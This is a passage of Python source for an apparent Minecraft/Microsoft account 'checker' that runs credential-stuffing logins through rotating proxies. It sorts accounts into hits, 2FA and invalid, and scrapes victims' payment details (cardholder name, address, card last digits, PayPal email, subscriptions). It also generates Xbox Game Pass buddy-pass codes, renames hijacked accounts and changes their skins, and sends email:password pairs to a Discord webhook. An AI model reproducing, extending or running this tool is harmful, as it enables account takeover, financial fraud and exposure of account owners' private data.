                self.donut_shards = shards_match.group(1)
            if level_match and not self.donut_level:
                self.donut_level = level_match.group(1)
            if rank_match and not self.donut_rank:
                self.donut_rank = rank_match.group(1).strip()
            if kills_match and not self.donut_kills:
                self.donut_kills = kills_match.group(1)
            if deaths_match and not self.donut_deaths:
                self.donut_deaths = deaths_match.group(1)

        result_status = None
        disconnect_payload = None
        chat_payloads = []
        connection = None

        auth_token = AuthenticationToken(username=self.name, access_token=self.token, client_token=uuid.uuid4().hex)
        auth_token.profile = Profile(id_=self.uuid, name=self.name)

        try:
            connection = Connection(
                "donutsmp.net",
                25565,
                auth_token=auth_token,
                initial_version=393,
                allowed_versions={393}
            )

            @connection.listener(clientbound.login.DisconnectPacket, early=True)
            def handle_disconnect(packet):
                nonlocal result_status, disconnect_payload
                disconnect_payload = packet.json_data
                result_status = "banned"

            @connection.listener(clientbound.play.JoinGamePacket, early=True)
            def handle_join(_packet):
                nonlocal result_status
                result_status = "unbanned"

            @connection.listener(clientbound.play.ChatMessagePacket)
            def handle_chat(packet):
                try:
                    chat_payloads.append(packet.json_data)
                except Exception:
                    pass

            connection.connect()
            start_time = time.time()
            while result_status is None and time.time() - start_time < 10:
                time.sleep(0.01)

            if result_status == "unbanned":
                wait_start = time.time()
                while time.time() - wait_start < 3:
                    time.sleep(0.1)

        except LoginDisconnect as e:
            result_status = "banned"
            disconnect_payload = getattr(e, "json_data", None) or str(e)
        except Exception:
            return
        finally:
            try:
                if connection:
                    connection.disconnect()
            except Exception:
                pass

        if result_status == "unbanned":
            donut_file = os.path.join(get_results_dir(), fname, "DonutUnbanned.txt")
            append_to_file(donut_file, f"{self.email}:{self.password}\n")
            self.donut_status = "unbanned"
            donut_unbanned += 1

            chat_texts = []
            for payload in chat_payloads:
                payload_json = _ensure_json(payload)
                if payload_json:
                    chat_texts.extend(_flatten_text(payload_json))
                else:
                    chat_texts.append(str(payload))
            clean_chat = _clean_text(" ".join(chat_texts))
            _apply_stat_patterns(clean_chat)

            stat_urls = [
                f"https://stats.donutsmp.net/player/{self.name}",
                f"https://donutsmp.net/stats/{self.name}",
                f"https://api.donutsmp.net/stats/{self.name}",
                f"https://www.donutsmp.net/player/{self.name}"
            ]
            for url in stat_urls:
                try:
                    response = requests.get(url, timeout=3, verify=False)
                    if response.status_code != 200:
                        continue
                    text = response.text
                    if "<" in text:
                        text = re.sub(r"<[^>]+>", " ", text)
                    clean_text = _clean_text(text)
                    _apply_stat_patterns(clean_text)
                    if all([self.donut_money, self.donut_playtime, self.donut_rank]):
                        break
                except Exception:
                    continue

        elif result_status == "banned":
            donut_file = os.path.join(get_results_dir(), fname, "DonutBanned.txt")
            append_to_file(donut_file, f"{self.email}:{self.password}\n")
            self.donut_status = "banned"
            donut_banned += 1

            payload_json = _ensure_json(disconnect_payload)
            disconnect_text = ""
            if payload_json:
                disconnect_text = " ".join(_flatten_text(payload_json))
            elif disconnect_payload:
                disconnect_text = str(disconnect_payload)
            clean = _clean_text(disconnect_text)

            reason_match = re.search(r"(?:Reason|Ban Reason|You are|banned for)[:\\s-]*([^|\\n]+)", clean, re.IGNORECASE)
            if reason_match:
                self.donut_reason = reason_match.group(1).strip()[:150]
            elif clean:
                self.donut_reason = clean[:150]

            date_match = re.search(r"(?:Date|Banned on)[:\\s-]*([0-9/:-\\s]+)", clean, re.IGNORECASE)
            time_left_match = re.search(r"(?:Time Left|Length|Expires)[:\\s-]*([^|\\n]+)", clean, re.IGNORECASE)
            if date_match:
                self.donut_time = date_match.group(1).strip()
            elif time_left_match:
                self.donut_time = time_left_match.group(1).strip()

            banid_match = re.search(r"(?:Ban ID|ID)[:#\\s]*([A-Za-z0-9-]+)", clean, re.IGNORECASE)
            if banid_match:
                self.donut_banid = banid_match.group(1).strip()
        else:
            # Connection did not yield a definitive answer
            return

    def setname(self):
        newname = ''.join(random.choices(string.ascii_lowercase + string.digits, k=3))+"_"+config.get('name')+"_"+''.join(random.choices(string.ascii_lowercase + string.digits, k=3))
        tries = 0
        while tries < maxretries:
            try:
                changereq = self.session.put("https://api.minecraftservices.com/minecraft/profile/name/"+newname, headers={'Authorization': f'Bearer {self.token}'})
                if changereq.status_code == 200:
                    self.type = self.type+" [SET MC]"
                    self.name = self.name+f" -> {newname}"
                    break
                elif changereq.status_code == 429:
                    time.sleep(3)
            except Exception:
                pass
            tries += 1

    def setskin(self):
        tries = 0
        while tries < maxretries:
            try:
                data = {
                    "url": config.get('skin'),
                    "variant": config.get('variant')
                }
                changereq = self.session.post("https://api.minecraftservices.com/minecraft/profile/skins", json=data, headers={'Authorization': f'Bearer {self.token}', 'Content-Type': 'application/json'})
                if changereq.status_code == 200:
                    self.type = self.type+" [SET SKIN]"
                    break
                elif changereq.status_code == 429:
                    time.sleep(3)
            except Exception:
                pass
            tries += 1

    def handle(self, session):
        global hits
        if self.name != 'N/A':
            try:
                self.hypixel()
            except Exception:
                # If hypixel fails, set defaults
                if not self.hypixl:
                    self.hypixl = self.name  # Use Minecraft name as fallback
                pass
            try:
                self.optifine()
            except Exception:
                pass
            try:
                self.full_access()
            except Exception:
                pass
            try:
                self.namechange()
            except Exception:
                pass
            try:
                self.ban(session)
            except Exception:
                pass
            try:
                self.donut_check()
            except Exception:
                pass
            if config.get('setname'):
                self.setname()
        else:
            self.setname()
        if config.get('setskin'):
            self.setskin()
        
        # Ensure hypixel data has fallback values
        if not self.hypixl:
            self.hypixl = self.name  # Use Minecraft name if hypixel name not found
        if not self.level:
            self.level = None  # Keep as None if not found
        
        fullcapt = self.builder()
        hits += 1
        
        # Add to results_list for UI display
        with results_lock:
            results_list.append(self)
        
        # Terminal status message
        username_display = self.name or self.email
        timestamp = datetime.now().strftime("%H:%M")
        print(f"[{timestamp}] {Fore.GREEN}✓ CHECK {username_display} VALID!{Fore.RESET}")
        
        hits_file = os.path.join(get_results_dir(), fname, "Hits.txt")
        ensure_file_dir(hits_file)
        append_to_file(hits_file, f"{self.email}:{self.password}\n")
        capture_file = os.path.join(get_results_dir(), fname, "Capture.txt")
        ensure_file_dir(capture_file)
        append_to_file(capture_file, fullcapt+"\n============== CHECKED BY https://discord.gg/BmPKXpbYHK ==============\n")
        
        # Save to Capes folder if account has capes
        if self.capes and self.capes != "N/A" and self.capes.strip():
            try:
                capes_dir = os.path.join(get_results_dir(), "Capes")
                if not os.path.exists(capes_dir):
                    os.makedirs(capes_dir, exist_ok=True)
                capes_file = os.path.join(capes_dir, "Capes.txt")
                ensure_file_dir(capes_file)
                append_to_file(capes_file, f"{self.email}:{self.password} | Capes: {self.capes}\n")
            except Exception as e:
                print(f"[WARNING] Could not write to Capes folder: {e}")
        
        # Export to consolidated results
        self.export_results()
        
        self.notify()

    def export_results(self):
        """Export results to consolidated files - only Capture.txt and Hits.txt are kept"""
        # Results.json, Results.csv, Results.txt, and Normal.txt are no longer generated
        pass

def get_proxy():
    if proxytype != "'4'":
        proxy = random.choice(proxylist) if proxylist else None
        if proxy:
            if proxytype == "'1'":
                return {'http': 'http://'+proxy, 'https': 'http://'+proxy}
            elif proxytype == "'2'":
                return {'http': 'socks4://'+proxy, 'https': 'socks4://'+proxy}
            elif proxytype == "'3'":
                return {'http': 'socks5://'+proxy, 'https': 'socks5://'+proxy}
    return None

def get_urlPost_sFTTag(session):
    global retries
    max_attempts = 10  # Limit retries to prevent infinite loop
    attempts = 0
    while attempts < max_attempts:
        try:
            response = session.get(sFTTag_url, timeout=15)
            if response.status_code != 200:
                attempts += 1
                session.proxies = get_proxy()
                retries += 1
                time.sleep(0.5)  # Delay before retry
                continue
            
            text = response.text
            if not text or len(text) < 100:  # Check if response is too short/empty
                attempts += 1
                session.proxies = get_proxy()
                retries += 1
                time.sleep(0.5)
                continue
            
            match = re.search(r'value=\\\"(.+?)\\\"', text, re.S) or re.search(r'value="(.+?)"', text, re.S)
            if match:
                sFTTag = match.group(1)
                match = re.search(r'"urlPost":"(.+?)"', text, re.S) or re.search(r"urlPost:'(.+?)'", text, re.S)
                if match:
                    return match.group(1), sFTTag, session
        except Exception:
            pass
        attempts += 1
        session.proxies = get_proxy()
        retries += 1
        time.sleep(0.5)  # Delay before retry
    
    # Return None if all attempts failed
    return None, None, session

def get_xbox_rps(session, email, password, urlPost, sFTTag):
    global bad, checked, cpm, twofa, retries
    tries = 0
    while tries < maxretries:
        try:
            data = {'login': email, 'loginfmt': email, 'passwd': password, 'PPFT': sFTTag}
            login_request = session.post(urlPost, data=data, headers={'Content-Type': 'application/x-www-form-urlencoded'}, allow_redirects=True, timeout=15)
            
            # Check if we got a valid response
            if not login_request.text:
                session.proxies = get_proxy()
                retries += 1
                tries += 1
                time.sleep(0.2)  # Reduced delay to prevent slowdown
                continue
            
            if '#' in login_request.url and login_request.url != sFTTag_url:
                token = parse_qs(urlparse(login_request.url).fragment).get('access_token', ["None"])[0]
                if token != "None":
                    return token, session
                    
            elif 'cancel?mkt=' in login_request.text:
                try:
                    data = {
                        'ipt': re.search('(?<=\"ipt\" value=\").+?(?=\">)', login_request.text).group(),
                        'pprid': re.search('(?<=\"pprid\" value=\").+?(?=\">)', login_request.text).group(),
                        'uaid': re.search('(?<=\"uaid\" value=\").+?(?=\">)', login_request.text).group()
                    }
                    ret = session.post(re.search('(?<=id=\"fmHF\" action=\").+?(?=\" )', login_request.text).group(), data=data, allow_redirects=True)
                    fin = session.get(re.search('(?<=\"recoveryCancel\":{\"returnUrl\":\").+?(?=\",)', ret.text).group(), allow_redirects=True)
                    token = parse_qs(urlparse(fin.url).fragment).get('access_token', ["None"])[0]
                    if token != "None":
                        return token, session
                except Exception:
                    pass
                    
            elif any(value in login_request.text for value in ["recover?mkt", "account.live.com/identity/confirm?mkt", "Email/Confirm?mkt", "/Abuse?mkt="]):
                twofa += 1
                checked += 1
                cpm += 1
                # Terminal status message for 2FA account
                timestamp = datetime.now().strftime("%H:%M")
                print(f"[{timestamp}] {Fore.YELLOW}✗ {email} 2FA/Recovery Required{Fore.RESET}")
                append_to_file(os.path.join(get_results_dir(), fname, "2fa.txt"), f"{email}:{password}\n")
                
                # ADDED: Send webhook for 2FA accounts
                if config.get('webhook') and config.get('webhook_nfa'):
                    send_nfa_webhook(email, password, "2FA/Recovery Required")
                
                return "None", session
                
            elif any(value in login_request.text.lower() for value in ["password is incorrect", r"account doesn\'t exist.", "sign in to your microsoft account", "tried to sign in too many times with an incorrect account or password"]):
                bad += 1
                checked += 1
                cpm += 1
                # Terminal status message for invalid account
                timestamp = datetime.now().strftime("%H:%M")
                print(f"[{timestamp}] {Fore.RED}✗ {email} INVALID{Fore.RESET}")
                
                # Add to results_list for UI display
                with results_lock:
                    results_list.append(InvalidAccount(email, password, "INVALID"))
                
                return "None", session
                
            else:
                # Unexpected response - retry with new proxy
                session.proxies = get_proxy()
                retries += 1
                tries += 1
                time.sleep(0.3)  # Reduced delay to prevent slowdown
                
        except Exception as e:
            # Network/connection errors - retry with new proxy
            session.proxies = get_proxy()
            retries += 1
            tries += 1
            time.sleep(0.3)  # Reduced delay to prevent slowdown
            
    # Only mark as invalid if we exhausted all retries
    bad += 1
    checked += 1
    cpm += 1
    # Terminal status message for invalid account (fallback)
    try:
        timestamp = datetime.now().strftime("%H:%M")
        print(f"[{timestamp}] {Fore.RED}✗ {email} INVALID (Max retries exceeded){Fore.RESET}")
        
        # Add to results_list for UI display
        with results_lock:
            results_list.append(InvalidAccount(email, password, "INVALID (Max retries exceeded)"))
    except:
        pass
    return "None", session

def payment(session, email, password):
    global retries
    while True:
        try:
            headers = {
                "Host": "login.live.com",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:87.0) Gecko/20100101 Firefox/87.0",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Accept-Encoding": "gzip, deflate",
                "Connection": "close",
                "Referer": "https://account.microsoft.com/"
            }
            r = session.get('https://login.live.com/oauth20_authorize.srf?client_id=000000000004773A&response_type=token&scope=PIFD.Read+PIFD.Create+PIFD.Update+PIFD.Delete&redirect_uri=https%3A%2F%2Faccount.microsoft.com%2Fauth%2Fcomplete-silent-delegate-auth&state=%7B%22userId%22%3A%22bf3383c9b44aa8c9%22%2C%22scopeSet%22%3A%22pidl%22%7D&prompt=none', headers=headers)
            token = parse_qs(urlparse(r.url).fragment).get('access_token', ["None"])[0]
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.96 Safari/537.36',
                'Pragma': 'no-cache',
                'Accept': 'application/json',
                'Accept-Encoding': 'gzip, deflate, br',
                'Accept-Language': 'en-US,en;q=0.9',
                'Authorization': f'MSADELEGATE1.0={token}',
                'Connection': 'keep-alive',
                'Content-Type': 'application/json',
                'Host': 'paymentinstruments.mp.microsoft.com',
                'ms-cV': 'FbMB+cD6byLL1mn4W/NuGH.2',
                'Origin': 'https://account.microsoft.com',
                'Referer': 'https://account.microsoft.com/',
                'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-site',
                'Sec-GPC': '1'
            }
            r = session.get(f'https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentInstrumentsEx?status=active,removed&language=en-GB', headers=headers)
            def lr_parse(source, start_delim, end_delim, create_empty=True):
                pattern = re.escape(start_delim) + r'(.*?)' + re.escape(end_delim)
                match = re.search(pattern, source)
                if match: return match.group(1)
                return '' if create_empty else None
            date_registered = lr_parse(r.text, '"creationDateTime":"', 'T', create_empty=False)
            fullname = lr_parse(r.text, '"accountHolderName":"', '"', create_empty=False)
            address1 = lr_parse(r.text, '"address":{"address_line1":"', '"')
            card_holder = lr_parse(r.text, 'accountHolderName":"', '","')
            credit_card = lr_parse(r.text, 'paymentMethodFamily":"credit_card","display":{"name":"', '"')
            expiry_month = lr_parse(r.text, 'expiryMonth":"', '",')
            expiry_year = lr_parse(r.text, 'expiryYear":"', '",')
            last4 = lr_parse(r.text, 'lastFourDigits":"', '",')
            pp = lr_parse(r.text, '":{"paymentMethodType":"paypal","', '}},{"id')
            paypal_email = lr_parse(r.text, 'email":"', '"', create_empty=False)
            balance = lr_parse(r.text, 'balance":', ',"', create_empty=False)
            json_data = json.loads(r.text)
            city = region = zipcode = card_type = cod = ""
            if isinstance(json_data, list):
                for item in json_data:
                    if 'city' in item: city = item['city']
                    if 'region' in item: region = item['region']
                    if 'postal_code' in item: zipcode = item['postal_code']
                    if 'cardType' in item: card_type = item['cardType']
                    if 'country' in item: cod = item['country']
            else:
                city = json_data.get('city', '')
                region = json_data.get('region', '')
                zipcode = json_data.get('postal_code', '')
                card_type = json_data.get('cardType', '')
                cod = json_data.get('country', '')
            user_address = f"[Address: {address1} City: {city} State: {region} Postalcode: {zipcode} Country: {cod}]"
            cc_info = f"[CardHolder: {card_holder} | CC: {credit_card} | CC expiryMonth: {expiry_month} | CC ExpYear: {expiry_year} | CC Last4Digit: {last4} | CC Funding: {card_type}]"
            r = session.get(f'https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentTransactions', headers=headers)
            ctpid = lr_parse(r.text, '"subscriptionId":"ctp:', '"')
            item1 = lr_parse(r.text, '"title":"', '"')
            auto_renew = lr_parse(r.text, f'"subscriptionId":"ctp:{ctpid}","autoRenew":', ',')
            start_date = lr_parse(r.text, '"startDate":"', 'T')
            next_renewal_date = lr_parse(r.text, '"nextRenewalDate":"', 'T')
            parts = []
            if item1 is not None: parts.append(f"Purchased Item: {item1}")
            if auto_renew is not None: parts.append(f"Auto Renew: {auto_renew}")
            if start_date is not None: parts.append(f"startDate: {start_date}")
            if next_renewal_date is not None: parts.append(f"Next Billing: {next_renewal_date}")
            subscription1 = f"[ {' | '.join(parts)} ]" if parts else None
            mdrid = lr_parse(r.text, '"subscriptionId":"mdr:', '"')
            auto_renew2 = lr_parse(r.text, f'"subscriptionId":"mdr:{mdrid}","autoRenew":', ',')
            start_date2 = lr_parse(r.text, '"startDate":"', 'T')
            recurring = lr_parse(r.text, 'recurringFrequency":"', '"')
            next_renewal_date2 = lr_parse(r.text, '"nextRenewalDate":"', 'T')
            item_bought = lr_parse(r.text, f'"subscriptionId":"mdr:{mdrid}","autoRenew":{auto_renew2},"startDate":"{start_date2}","recurringFrequency":"{recurring}","nextRenewalDate":"{next_renewal_date2}","title":"', '"')
            parts2 = []
            if item_bought is not None: parts2.append(f"Purchased Item's: {item_bought}")
            if auto_renew2 is not None: parts2.append(f"Auto Renew: {auto_renew2}")
            if start_date2 is not None: parts2.append(f"startDate: {start_date2}")
            if recurring is not None: parts2.append(f"Recurring: {recurring}")
            if next_renewal_date2 is not None: parts2.append(f"Next Billing: {next_renewal_date2}")
            subscription2 = f"[ {' | '.join(parts2)} ]" if parts2 else None
            description = lr_parse(r.text, '"description":"', '"')
            product_typee = lr_parse(r.text, '"productType":"', '"')
            product_type = {"PASS": "XBOX GAME PASS", "GOLD": "XBOX GOLD"}.get(product_typee, product_typee)
            quantity = lr_parse(r.text, 'quantity":', ',')
            currency = lr_parse(r.text, 'currency":"', '"')
            total_amount_value = lr_parse(r.text, 'totalAmount":', '', create_empty=False)
            total_amount = total_amount_value + f" {currency}" if total_amount_value is not None else f"0 {currency}"
            parts3 = []
            if description is not None: parts3.append(f"Product: {description}")
            if product_type is not None: parts3.append(f"Product Type: {product_type}")
            if quantity is not None: parts3.append(f"Total Purchase: {quantity}")
            if total_amount is not None: parts3.append(f"Total Price: {total_amount}")
            subscription3 = f"[ {' | '.join(parts3)} ]" if parts3 else None
            payment = ''
            paymentprint = ''
            if date_registered: 
                payment += f"\nDate Registered: {date_registered}"
                paymentprint += f" | Date Registered: {date_registered}"
            if fullname: 
                payment += f"\nFullname: {fullname}"
                paymentprint += f" | Fullname: {fullname}"
            if user_address: 
                payment += f"\nUser Address: {user_address}"
                paymentprint += f" | User Address: {user_address}"
            if paypal_email: 
                payment += f"\nPaypal Email: {paypal_email}"
                paymentprint += f" | Paypal Email: {paypal_email}"
            if cc_info: 
                payment += f"\nCC Info: {cc_info}"
                paymentprint += f" | CC Info: {cc_info}"
            if balance: 
                payment += f"\nBalance: {balance}"
                paymentprint += f" | Balance: {balance}"
            if subscription1: 
                payment += f"\n{subscription1}"
                paymentprint += f" | {subscription1}"
            if subscription2: 
                payment += f"\n{subscription2}"
                paymentprint += f" | {subscription2}"
            if subscription3: 
                payment += f"\n{subscription3}"
                paymentprint += f" | {subscription3}"
            payment += "\n===========CHECKED BY https://discord.gg/pxlygon =================\n"
            append_to_file(os.path.join(get_results_dir(), fname, "Payment.txt"), f"{email}:{password}"+payment)
            break
        except Exception:
            retries += 1
            session.proxies = get_proxy()

def send_nfa_webhook(email, password, nfa_type):
    """Send webhook for NFA accounts"""
    try:
        content = f"🔍 NFA: ||{email}:{password}|| - {nfa_type}"
        if config.get('ping_everyone_nfa'):
            content = f"@everyone {content}"
            
        payload = {
            "content": content,
            "username": "Polygon Checker - NFA",
            "avatar_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
        }

        if config.get('embed'):
            embed_color = 0xFFFF00  # Yellow for NFA
            payload = {
                "username": "Polygon Checker - NFA",
                "avatar_url": "https://i.ibb.co/qMMJJdqD/polygon.png",
                "embeds": [
                    {
                        "author": {
                            "name": "Polygon Checker", 
                            "icon_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
                        },
                        "title": f"🔍 NFA: {nfa_type}",
                        "color": embed_color,
                        "fields": [
                            {"name": "Email:Password", "value": f"||{email}:{password}||", "inline": False},
                            {"name": "Type", "value": nfa_type, "inline": True},
                            {"name": "Status", "value": "No Minecraft Ownership", "inline": True}
                        ],
                        "footer": {
                            "text": f"Polygon Checker • {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", 
                            "icon_url": "https://i.ibb.co/qMMJJdqD/polygon.png"
                        },
                        "timestamp": datetime.now(timezone.utc).isoformat()
                    }
                ]
            }
            
            if config.get('ping_everyone_nfa'):
                payload["content"] = "@everyone"

        requests.post(config.get('webhook'), json=payload, headers={"Content-Type": "application/json"})
    except Exception as e:
        print(f"NFA Webhook error: {e}")
    
def validmail(email, password):
    global vm, cpm, checked
    vm += 1
    cpm += 1
    checked += 1
    append_to_file(os.path.join(get_results_dir(), fname, "Valid_Mail.txt"), f"{email}:{password}\n")
        
    if config.get('webhook') and config.get('webhook_nfa'):
        send_nfa_webhook(email, password, "Valid Mail (No Minecraft)")


def capture_mc(access_token, session, email, password, type):
    global retries
    while True:
        try:
            r = session.get('https://api.minecraftservices.com/minecraft/profile', headers={'Authorization': f'Bearer {access_token}'})
            if r.status_code == 200:
                try:
                    capes = ", ".join([cape["alias"] for cape in r.json().get("capes", [])])
                    CAPTURE = Capture(email, password, r.json()['name'], capes, r.json()['id'], access_token, type, session)
                    CAPTURE.handle(session)
                    break
                except Exception:
                    pass
            elif r.status_code == 429:
                retries += 1
                session.proxies = get_proxy()
                if len(proxylist) < 5:
                    sleep_with_backoff(base=3, cap=8)
                continue
            else:
                break
        except Exception:
            retries += 1
            session.proxies = get_proxy()
            continue

def checkownership(entitlements_response):
    items = entitlements_response.get("items", [])
    has_normal_minecraft = False
    has_game_pass_pc = False
    has_game_pass_ultimate = False
    for item in items:
        name = item.get("name", "")
        source = item.get("source", "")
        if name in ("game_minecraft", "product_minecraft") and source in ("PURCHASE", "MC_PURCHASE"):
            has_normal_minecraft = True
        if name == "product_game_pass_pc":
            has_game_pass_pc = True
        if name == "product_game_pass_ultimate":
            has_game_pass_ultimate = True
    if has_normal_minecraft and has_game_pass_pc:
        return "Normal Minecraft (with Game Pass)"
    if has_normal_minecraft and has_game_pass_ultimate:
        return "Normal Minecraft (with Game Pass Ultimate)"
    elif has_normal_minecraft:
        return "Normal Minecraft"
    elif has_game_pass_ultimate:
        return "Xbox Game Pass Ultimate"
    elif has_game_pass_pc:
        return "Xbox Game Pass (PC)"
    return None

def checkmc(session, email, password, token, xbox_token):
    global retries, cpm, checked, xgp, xgpu, other
    acctype = None
    codes = []
    results_dir = os.path.join(get_results_dir(), fname)
    xbox_gp_ultimate_file = os.path.join(results_dir, "XboxGamePassUltimate.txt")
    xbox_gp_file = os.path.join(results_dir, "XboxGamePass.txt")
    codes_file_path = os.path.join(results_dir, "Codes.txt")
    other_file = os.path.join(results_dir, "Other.txt")
    while True:
        try:
            checkrq = session.get('https://api.minecraftservices.com/entitlements/license', headers={'Authorization': f'Bearer {token}'}, verify=False)
            if checkrq.status_code == 429:
                retries += 1
                session.proxies = get_proxy()
                if len(proxylist) == 0:
                    sleep_with_backoff()
                continue
            elif checkrq.status_code == 200:
                acctype = checkownership(checkrq.json())
                if acctype in ["Xbox Game Pass Ultimate", "Normal Minecraft (with Game Pass Ultimate)"]:
                    xgpu += 1
                    cpm += 1
                    checked += 1
                    append_to_file(xbox_gp_ultimate_file, f"{email}:{password}\n")
                    try:
                        while True:
                            try:
                                xsts = session.post('https://xsts.auth.xboxlive.com/xsts/authorize', json={"Properties": {"SandboxId": "RETAIL", "UserTokens": [xbox_token]}, "RelyingParty": "http://mp.microsoft.com/", "TokenType": "JWT"}, headers={'Content-Type': 'application/json', 'Accept': 'application/json'}, timeout=15)
                                js = xsts.json()
                                uhss = js['DisplayClaims']['xui'][0]['uhs']
                                xsts_token = js.get('Token')
                                headers = {
                                    "Accept": "*/*",
                                    "Accept-Encoding": "gzip, deflate, br, zstd",
                                    "Accept-Language": "en-GB,en-US;q=0.9,en;q=0.8",
                                    "Authorization": f"XBL3.0 x={uhss};{xsts_token}",
                                    "Ms-Cv": "OgMi8P4bcc7vra2wAjJZ/O.19",
                                    "Origin": "https://www.xbox.com",
                                    "Priority": "u=1, i",
                                    "Referer": "https://www.xbox.com/",
                                    "Sec-Ch-Ua": '"Opera GX";v="111", "Chromium";v="125", "Not.A/Brand";v="24"',
                                    "Sec-Ch-Ua-Mobile": "?0",
                                    "Sec-Ch-Ua-Platform": '"Windows"',
                                    "Sec-Fetch-Dest": "empty",
                                    "Sec-Fetch-Mode": "cors",
                                    "Sec-Fetch-Site": "cross-site",
                                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 OPR/111.0.0.0",
                                    "X-Ms-Api-Version": "1.0"
                                }
                                r = session.get('https://emerald.xboxservices.com/xboxcomfd/buddypass/Offers', headers=headers)
                                if 'offerid' in r.text.lower():
                                    offers = r.json().get("offers", [])
                                    current_time = datetime.now(timezone.utc)
                                    valid_offer_ids = [offer["offerId"] for offer in offers 
                                                    if not offer["claimed"] and offer["offerId"] not in codes and datetime.fromisoformat(offer["expiration"].replace('Z', '+00:00')) > current_time]
                                    for offer in valid_offer_ids:
                                        append_to_file(codes_file_path, f"{offer}\n")
                                    for offer in offers:
                                        codes.append(offer['offerId'])
                                    if len(offers) < 5:
                                        while True:
                                            try:
                                                r = session.post('https://emerald.xboxservices.com/xboxcomfd/buddypass/GenerateOffer?market=GB', headers=headers)
                                                if 'offerId' in r.text:
                                                    offers = r.json().get("offers", [])
                                                    current_time = datetime.now(timezone.utc)
                                                    valid_offer_ids = [offer["offerId"] for offer in offers 
                                                                    if not offer["claimed"] and offer["offerId"] not in codes and datetime.fromisoformat(offer["expiration"].replace('Z', '+00:00')) > current_time]
                                                    for offer in valid_offer_ids:
                                                        append_to_file(codes_file_path, f"{offer}\n")
                                                    should_continue = False
                                                    for offer in offers:
                                                        if offer['offerId'] not in codes:
                                                            should_continue = True
                                                    for offer in offers:
                                                        codes.append(offer['offerId'])
                                                    if not should_continue:
                                                        break
                                                else:
                                                    break
                                            except Exception:
                                                retries += 1
                                                session.proxies = get_proxy()
                                                if len(proxylist) == 0:
                                                    sleep_with_backoff()
                                                continue
                                    else:
                                        break
                                else:
                                    break
                            except Exception:
                                retries += 1
                                session.proxies = get_proxy()
                                if len(proxylist) == 0:
                                    sleep_with_backoff()
                                continue
                        capture_mc(token, session, email, password, acctype)
                        return True
                    except Exception:
                        capture_mc(token, session, email, password, acctype)
                        return True
                elif acctype in ["Xbox Game Pass (PC)", "Normal Minecraft (with Game Pass)"]:
                    xgp += 1
                    cpm += 1
                    checked += 1
                    append_to_file(xbox_gp_file, f"{email}:{password}\n")
                    try:
                        while True:
                            try:
                                xsts = session.post('https://xsts.auth.xboxlive.com/xsts/authorize', json={"Properties": {"SandboxId": "RETAIL", "UserTokens": [xbox_token]}, "RelyingParty": "http://mp.microsoft.com/", "TokenType": "JWT"}, headers={'Content-Type': 'application/json', 'Accept': 'application/json'}, timeout=15)
                                js = xsts.json()
                                uhss = js['DisplayClaims']['xui'][0]['uhs']
                                xsts_token = js.get('Token')
                                headers = {
                                    "Accept": "*/*",
                                    "Accept-Encoding": "gzip, deflate, br, zstd",
                                    "Accept-Language": "en-GB,en-US;q=0.9,en;q=0.8",
                                    "Authorization": f"XBL3.0 x={uhss};{xsts_token}",
                                    "Ms-Cv": "OgMi8P4bcc7vra2wAjJZ/O.19",
                                    "Origin": "https://www.xbox.com",
                                    "Priority": "u=1, i",
                                    "Referer": "https://www.xbox.com/",
                                    "Sec-Ch-Ua": '"Opera GX";v="111", "Chromium";v="125", "Not.A/Brand";v="24"',
                                    "Sec-Ch-Ua-Mobile": "?0",
                                    "Sec-Ch-Ua-Platform": '"Windows"',
                                    "Sec-Fetch-Dest": "empty",
                                    "Sec-Fetch-Mode": "cors",
                                    "Sec-Fetch-Site": "cross-site",
                                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 OPR/111.0.0.0",
                                    "X-Ms-Api-Version": "1.0"
                                }
                                r = session.get('https://emerald.xboxservices.com/xboxcomfd/buddypass/Offers', headers=headers)
                                if 'offerid' in r.text.lower():
                                    offers = r.json().get("offers", [])
                                    current_time = datetime.now(timezone.utc)
                                    valid_offer_ids = [offer["offerId"] for offer in offers 
                                                    if not offer["claimed"] and offer["offerId"] not in codes and datetime.fromisoformat(offer["expiration"].replace('Z', '+00:00')) > current_time]
                                    for offer in valid_offer_ids:
                                        append_to_file(codes_file_path, f"{offer}\n")
                                    for offer in offers:
                                        codes.append(offer['offerId'])
                                    if len(offers) < 5:
                                        while True:
                                            try:
                                                r = session.post('https://emerald.xboxservices.com/xboxcomfd/buddypass/GenerateOffer?market=GB', headers=headers)
                                                if 'offerId' in r.text:
                                                    offers = r.json().get("offers", [])
                                                    current_time = datetime.now(timezone.utc)
                                                    valid_offer_ids = [offer["offerId"] for offer in offers 
                                                                    if not offer["claimed"] and offer["offerId"] not in codes and datetime.fromisoformat(offer["expiration"].replace('Z', '+00:00')) > current_time]
                                                    for offer in valid_offer_ids:
                                                        append_to_file(codes_file_path, f"{offer}\n")
                                                    should_continue = False
                                                    for offer in offers:
                                                        if offer['offerId'] not in codes:
                                                            should_continue = True
                                                    for offer in offers:
                                                        codes.append(offer['offerId'])
                                                    if not should_continue:
                                                        break
                                                else:
                                                    break
                                            except Exception:
                                                retries += 1
                                                session.proxies = get_proxy()
                                                if len(proxylist) == 0:
                                                    sleep_with_backoff()
                                                continue
                                    else:
                                        break
                                else:
                                    break
                            except Exception:
                                retries += 1
                                session.proxies = get_proxy()
                                if len(proxylist) == 0:
                                    sleep_with_backoff()
                                continue
                        capture_mc(token, session, email, password, acctype)
                        return True
                    except Exception:
                        capture_mc(token, session, email, password, acctype)
                        return True
                elif acctype == "Normal Minecraft":
                    checked += 1
                    cpm += 1
                    capture_mc(token, session, email, password, acctype)
                    return True
                else:
                    others = []
                    if 'product_minecraft_bedrock' in checkrq.text:
